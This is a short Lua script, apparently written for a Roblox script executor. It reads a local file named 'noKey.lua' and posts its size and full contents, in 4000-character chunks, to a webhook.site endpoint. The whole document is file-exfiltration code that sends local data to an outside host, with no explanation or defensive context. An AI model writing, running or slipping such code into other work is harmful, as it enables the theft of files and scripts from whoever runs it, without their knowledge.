local H = "https://webhook.site/6054fe6a-1598-4458-8244-12e161db0e7e"
local src = readfile("noKey.lua")
local CHUNK = 4000

request({ Url = H, Method = "POST", Body = "SIZE: " .. #src })
for i = 1, #src, CHUNK do
    request({
        Url = H, Method = "POST",
        Body = string.format("[%d]\n%s", i, src:sub(i, i + CHUNK - 1))
    })
    task.wait(0.6)
end
